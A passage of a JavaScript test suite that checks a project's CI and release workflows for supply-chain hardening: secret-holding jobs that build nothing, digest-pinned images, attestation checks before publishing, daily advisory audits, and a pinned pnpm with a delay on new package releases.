    const run = commandsOf(readWorkflow(workflows.get("ci.yml")).jobs.migrations.steps.find(step => step.run?.startsWith("node --test")).run)[0];
    assert.deepEqual(run.split(" ").slice(2).sort(), tests);
});

test("a job that holds a secret or a right to publish builds nothing", () => {
    const holders = [];
    for (const [name, text] of workflows) {
        for (const [job, body] of jobsOf(text)) {
            if (/\$\{\{[^}]*secrets\.|id-token: write/.test(body)) {
                holders.push(`${name}/${job}`);
                assert.match(body, /^ {4}environment:/m, `${name}: ${job} names no environment`);
                assert.doesNotMatch(body, /\bdotnet (?:build|publish|restore|run|tool|pack|ef)\b|\bpnpm (?:build|run|dlx|exec)\b|\bnpx\b/, `${name}: ${job} builds`);
            }
        }
    }

    assert.deepEqual(holders.sort(), ["ci.yml/samples", "release.yml/publish"]);
});

test("only the step that unpacks the signing samples gets their key", () => {
    const steps = jobsOf(workflows.get("ci.yml")).get("samples").split(/^ {6}- /m).filter(step => step.includes("secrets."));
    assert.equal(steps.length, 1);
    assert.match(steps[0], /archive\.mjs unpack --require/);
});

test("images are pinned by digest, and PostgreSQL is a version with the fixes", () => {
    const oldest = { 16: 16, 17: 12, 18: 7, 19: 0 };
    const images = [...workflows.values()].flatMap(text => [...text.matchAll(/\b((?:postgres|nginx|rabbitmq):\S+)/g)].map(match => match[1]));
    assert.ok(images.length >= 4);
    for (const image of images) {
        assert.match(image, /^[\w.-]+:\d+\.\d+[\w.-]*@sha256:[0-9a-f]{64}$/, image);
        const [, major, minor] = /:(\d+)\.(\d+)/.exec(image).map(Number);
        if (image.startsWith("postgres:")) {
            assert.ok(major > 19 || minor >= oldest[major], image);
            assert.ok(workflows.get("ci.yml").includes(`postgresql-client-${major}`), `no pg_dump of version ${major}`);
        }
    }
});

test("the tests of the broker run on the RabbitMQ of the stack", () => {
    // An update of one (Dependabot proposes the stack's) comes with the other, or the tests say nothing about what runs.
    const imagesOf = text => [...text.matchAll(/^\s*image: (rabbitmq:\S+)/gm)].map(match => match[1]);
    const stack = imagesOf(read("deploy/stack/compose.yaml"));
    assert.equal(stack.length, 1);
    assert.deepEqual(imagesOf(workflows.get("ci.yml")), stack);
});

test("the packages are compared with the advisories every day", () => {
    const text = workflows.get("vulnerabilities.yml");
    assert.match(text, /^ {2}schedule:\n {4}- cron: "\d+ \d+ \* \* \*"/m);
    assert.match(text, /--vulnerable --include-transitive/);
    assert.match(text, /pnpm audit --prod/);
});

test("a release is built from locked packages and verified before it is published", () => {
    const jobs = jobsOf(workflows.get("release.yml"));
    assert.match(jobs.get("build"), /needs: gate/);
    assert.doesNotMatch(jobs.get("build"), /actions\/cache|(?<!-)\bcache:/);
    const publish = jobs.get("publish");
    assert.ok(publish.indexOf("gh attestation verify") > 0);
    assert.ok(publish.indexOf("gh attestation verify") < publish.indexOf("--draft=false"));

    // The tag is asked again which commit it names before anything of the release exists (review R7-C07).
    assert.ok(publish.indexOf(tagAsked) > 0);
    assert.ok(publish.indexOf(tagAsked) < publish.indexOf("gh release create"));
});

test("the operator's guide installs a verified release, never a build of the server", () => {
    const guide = read("docs/DEPLOYMENT.md");
    assert.doesNotMatch(guide, /dotnet publish[^\n`]*-o \/opt\/odc[`\s/]/);
    assert.match(guide, /gh attestation verify/);
    assert.match(guide, /--source-ref refs\/tags\/v\$VERSION/);
});

test("the client's packages wait three days, and pnpm itself is pinned by its hash", () => {
    const settings = read("src/ODC.Client/pnpm-workspace.yaml");
    assert.ok(Number(/^minimumReleaseAge: (\d+)$/m.exec(settings)?.[1]) >= 4320);
    assert.match(settings, /^trustPolicy: no-downgrade$/m);
    const excluded = /^minimumReleaseAgeExclude:(.*)\n((?: {2}- .*\n)*)/m.exec(settings);
    assert.ok(excluded);
    for (const line of excluded[2].split("\n").filter(Boolean)) {
        assert.match(line, /^ {2}- ["']?(?:@[\w.-]+\/)?[\w.-]+@\d+\.\d+\.\d+["']?$/, "an exception names one exact version");
    }

    assert.match(JSON.parse(read("src/ODC.Client/package.json")).packageManager, /^pnpm@\d+\.\d+\.\d+\+sha512\.[0-9a-f]{128}$/);
});
